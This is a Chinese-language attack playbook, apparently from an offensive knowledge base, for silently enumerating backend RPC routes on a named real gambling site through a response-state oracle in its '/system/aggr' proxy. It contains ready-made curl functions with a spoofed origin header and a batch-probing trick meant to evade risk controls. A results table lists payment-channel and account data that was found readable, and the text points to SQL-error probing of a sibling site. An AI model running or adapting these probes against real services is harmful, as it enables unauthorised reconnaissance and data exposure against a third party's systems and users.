# flex.spellwin.com /system/aggr?q=<route>：三态路由存在性 oracle

## 1. 原理与前置

- `/system/aggr` 是 flex 系前台的「内部聚合代理」：`q` 参数即后端 RPC 路由名，服务端按名查表分发到 gRPC 后端。
- 三种返回形态天然构成路由存在性预言机，**不需要任何凭据**即可区分：
  - **404**：路由未注册 → `{"error":{"code":404,"message":"Not found"}}`（约 46B）
  - **AUTH-403**：路由已注册但需凭据 → `metadata.type=["AUTH"]`、`code:403`（约 109B）
  - **DATA**：路由已注册且当前凭据可读 → 真实业务 JSON
- **前置**：目标边缘可达；`curl --noproxy '*'` 直连（走代理会改写响应体）；单发间隔 ≥2s。
- 头：`x-origin: https://<主站域名>`（缺失会被当跨域拒绝）、`Content-Type: application/json`、`-d '{}'`。
- 若边缘域名解析不到，用 `--resolve <host>:443:<源站IP>` 钉源站，SNI/Host 不变。

## 2. 三个基线请求（必做）

```bash
H=https://flex.spellwin.com; O='x-origin: https://spellwingaming.com'
P() { curl -sS --noproxy '*' -X POST "$H/system/aggr?q=$1" -H "$O" \
        -H 'Content-Type: application/json' -d '{}' -w '\n--- %{http_code} %{size_download}B\n'; }
P /zzzq              # 负控：404 / ~46B
P /user/wallet/withdraw   # 已挂载需鉴权：AUTH / ~109B（不带 JWT 时）
P /paysystem/get     # 存在的读面：DATA / 数 KB 支付通道列表
```

判读顺序：先跑 `/zzzq` 记住 404 的**长度 + 文案 + md5**，再跑待测路由。长度/形态与负控一致即「不存在」；出现 `metadata.type=["AUTH"]` 即「存在但需凭据」；出现业务字段即「存在且当前可读」。

## 3. 批量探测：q 可重复

```bash
curl -sS --noproxy '*' -X POST \
  "$H/system/aggr?q=/user/config&q=/paysystem/get&q=/banner/list&q=/zzzq" \
  -H "$O" -H 'Content-Type: application/json' -d '{}'
# → 返回与 q 出现顺序一一对应的数组，每元素独立是 DATA / AUTH-403 / 404
```

价值：72 条候选路由只用数发请求即可完成枚举，显著降低风控暴露面（实测路线见 `/root/artex/data/tasks/123/i64623/route_enum.json`）。
注意前缀节点（`/system`、`/user`、`/info`、`/country`、`/locale`）会返回 13B 空 error 体（`{"error": {}}`），这是「前缀存在但自身无处理器」的第四态，不要误判成 404。

## 4. 实测结果（task#123，2026-11-10）

| q | 形态 | 说明 |
|---|---|---|
| `/zzzq` | 404 / ~46B | 负控 |
| `/user/wallet/withdraw`（无 JWT） | AUTH 403 / ~109B | 存在但需凭据 |
| `/paysystem/get` | DATA / ~8.7KB | 支付通道清单（payment_id/name/alias/图标） |
| `/user/bonus/wheel/list` | DATA / ~7.8KB | 活动清单 |
| `/banner/list` | DATA / ~16.7KB | 站点 banner 全量 |
| `/user/get`、`/user/balance`、`/user/safebox/balance`、`/oauth/list` | DATA | 当前凭据下的账户/配置读面 |
| `/system`、`/user`、`/info`、`/country`、`/locale` | 13B 空 error | 前缀节点，非 404 |

## 5. 边界

- 本条只覆盖**路由存在性探测 + 匿名/低权可读面清单**；
- 同信道的 **gRPC 元数据回吐、Sequelize 原始 SQL 泄露（NUL 字节探针 → `SequelizeDatabaseError`）** 已完整记录在 kb#1150（`flex.ego.games` 同族实例），复用时直接取该条，不要重复手搓。
- 未取得任何写面/资金面成功响应，按 info-expose 定级。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| 全为 46B 404 | `q` 少了前导 `/`；或打到了主站前端域名而非 flex 边缘域 |
| 全为 403/HTML | 缺 `x-origin` 头或被 CDN 拦；补头并 `--noproxy '*'` |
| 响应被改写 / 000 | 走了本机 mitm 代理；必须 `--noproxy '*'` |
| 数组长度对不上 | q 重复次数与服务端去重策略不一致；逐条复核 |
| 误判前缀节点为不存在 | 13B `{"error": {}}` 是「前缀存在无处理器」，与 46B 404 不同 |